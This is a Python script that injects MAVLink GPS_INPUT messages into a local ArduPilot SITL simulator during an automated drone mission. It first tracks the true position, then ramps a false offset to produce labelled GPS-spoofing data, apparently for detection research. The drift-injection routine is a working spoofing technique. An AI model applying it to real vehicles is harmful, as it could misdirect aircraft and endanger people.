#!/usr/bin/env python3
"""Fly the clean mission while continuously feeding GPS_INPUT (gps_id=1,
the blended secondary GPS -- matching the project's own gps_injection.py
mechanism and config_gps_injection.param settings) that tracks the TRUE
position until the attack window, then ramps away from it -- the actual
GPS-spoofing attack the dataset was missing.

GPS2 is configured (GPS2_TYPE=14 "MAV", blended via GPS_BLEND_MASK=7) to
require live external GPS_INPUT to be healthy at all, so this script feeds
truthful data from before arming, exactly mirroring how a real spoofing
attack must first track the genuine signal before pulling it away.

SINGLE-THREADED by design: one connection, one loop, recv-then-send each
iteration -- exactly the pattern the project's own gps_injection.py uses.
An earlier version used a background thread to send GPS_INPUT while the
main thread recv'd on the same socket concurrently; that crashed the SITL
process outright (pymavlink connections are not safe for concurrent
send+recv from two threads on one socket)."""
import sys
import time
import json
from pymavlink import mavutil

ATTACK_START_S = float(sys.argv[1])
ATTACK_DURATION_S = float(sys.argv[2])
RAMP_RATE_DEG_PER_S = float(sys.argv[3])
TIMELINE_OUT = sys.argv[4]


def wait_ack(mav, cmd, timeout=10):
    t0 = time.time()
    while time.time() - t0 < timeout:
        ack = mav.recv_match(type='COMMAND_ACK', blocking=True, timeout=timeout)
        if ack and ack.command == cmd:
            return ack
    return None


def send_gps_input(mav, lat, lon, alt, offset_deg):
    inj_lat = int(lat + offset_deg * 1e7)
    inj_lon = int(lon + offset_deg * 1e7)
    mav.mav.gps_input_send(
        time_usec=int(time.time() * 1e6),
        gps_id=1, ignore_flags=1,  # ignore ALT -- avoids a spurious "Baro: GPS alt error" PreArm failure
        time_week=0, time_week_ms=0,
        fix_type=6,
        lat=inj_lat, lon=inj_lon, alt=alt,
        hdop=0.8, vdop=1.2,
        vn=0, ve=0, vd=0,
        speed_accuracy=0.1, horiz_accuracy=1.0, vert_accuracy=1.5,
        satellites_visible=12, yaw=0
    )


def main():
    print("[+] Connecting to tcp:localhost:5762 ...")
    mav = mavutil.mavlink_connection('tcp:localhost:5762', source_system=255)
    mav.wait_heartbeat(timeout=60)
    print(f"[+] Heartbeat received (system {mav.target_system})")

    mav.mav.request_data_stream_send(mav.target_system, mav.target_component,
        mavutil.mavlink.MAV_DATA_STREAM_ALL, 10, 1)

    true_lat = true_lon = true_alt = None

    def pump(timeout=0.15):
        """One recv + one gps_input send -- the single-threaded rhythm."""
        nonlocal true_lat, true_lon, true_alt
        msg = mav.recv_match(type=['GLOBAL_POSITION_INT', 'STATUSTEXT', 'HEARTBEAT'],
                              blocking=True, timeout=timeout)
        if msg and msg.get_type() == 'GLOBAL_POSITION_INT':
            true_lat, true_lon, true_alt = msg.lat, msg.lon, msg.alt
        if true_lat is not None:
            send_gps_input(mav, true_lat, true_lon, true_alt, current_offset[0])
        return msg

    current_offset = [0.0]  # mutable cell so pump() sees live updates

    print("[+] Feeding true GPS2 position for 15s to establish a healthy secondary fix...")
    t0 = time.time()
    while time.time() - t0 < 15.0:
        pump()
    print(f"[+] GPS2 truth established (lat={true_lat}, lon={true_lon})")

    print("[+] Mode GUIDED, arm, takeoff...")
    mav.set_mode_apm('GUIDED')
    t0 = time.time()
    while time.time() - t0 < 2.0:
        pump()

    mav.mav.command_long_send(mav.target_system, mav.target_component,
        mavutil.mavlink.MAV_CMD_COMPONENT_ARM_DISARM, 0, 1, 0, 0, 0, 0, 0, 0)
    wait_ack(mav, mavutil.mavlink.MAV_CMD_COMPONENT_ARM_DISARM)
    t0 = time.time()
    armed = False
    while time.time() - t0 < 15:
        msg = pump()
        if msg and msg.get_type() == 'HEARTBEAT' and (msg.base_mode & mavutil.mavlink.MAV_MODE_FLAG_SAFETY_ARMED):
            armed = True
            break
    if not armed:
        print("[!] Failed to arm")
        sys.exit(1)
    print("[+] ARMED")

    mav.mav.command_long_send(mav.target_system, mav.target_component,
        mavutil.mavlink.MAV_CMD_NAV_TAKEOFF, 0, 0, 0, 0, 0, 0, 0, 20)
    wait_ack(mav, mavutil.mavlink.MAV_CMD_NAV_TAKEOFF)
    t0 = time.time()
    while time.time() - t0 < 40:
        msg = pump()
        if msg and msg.get_type() == 'GLOBAL_POSITION_INT' and msg.relative_alt / 1000.0 >= 15:
            break
    print("[+] Airborne")

    mav.mav.command_long_send(mav.target_system, mav.target_component,
        mavutil.mavlink.MAV_CMD_DO_SET_MISSION_CURRENT, 0, 1, 0, 0, 0, 0, 0, 0)
    t0 = time.time()
    while time.time() - t0 < 1.0:
        pump()

    mav.set_mode_apm('AUTO')
    flight_start = time.time()
    print(f"[+] AUTO -- flying mission (attack at t={ATTACK_START_S}s for {ATTACK_DURATION_S}s)...")

    timeline = {'flight_start_unix': flight_start}
    drift_triggered = False
    drift_stopped = False
    drift_start_time = None

    t_loop_start = time.time()
    while time.time() - t_loop_start < 240:
        now = time.time()
        elapsed = now - flight_start

        if drift_triggered and not drift_stopped:
            current_offset[0] = RAMP_RATE_DEG_PER_S * (now - drift_start_time)

        msg = pump()
        if msg and msg.get_type() == 'STATUSTEXT':
            print(f"[STATUSTEXT] {msg.text}")

        if not drift_triggered and elapsed >= ATTACK_START_S:
            print(f"[!] Starting GPS spoof drift at t={elapsed:.1f}s "
                  f"({RAMP_RATE_DEG_PER_S*1e5:.2f} x1e-5 deg/s)")
            drift_triggered = True
            drift_start_time = now
            timeline['spoof_start_unix'] = now

        if drift_triggered and not drift_stopped and elapsed >= ATTACK_START_S + ATTACK_DURATION_S:
            print(f"[!] Stopping GPS spoof drift at t={elapsed:.1f}s")
            current_offset[0] = 0.0
            drift_stopped = True
            timeline['spoof_end_unix'] = now
            break

    print("[+] Commanding RTL...")
    mav.set_mode_apm('RTL')
    t0 = time.time()
    while time.time() - t0 < 90:
        msg = pump()
        if msg and msg.get_type() == 'HEARTBEAT' and not (msg.base_mode & mavutil.mavlink.MAV_MODE_FLAG_SAFETY_ARMED):
            print("[+] Landed and disarmed")
            break

    with open(TIMELINE_OUT, 'w') as f:
        json.dump(timeline, f, indent=2)
    print(f"[+] Timeline saved: {timeline}")
    print("\n=== GPS SPOOFING FLIGHT COMPLETE ===")


if __name__ == '__main__':
    main()
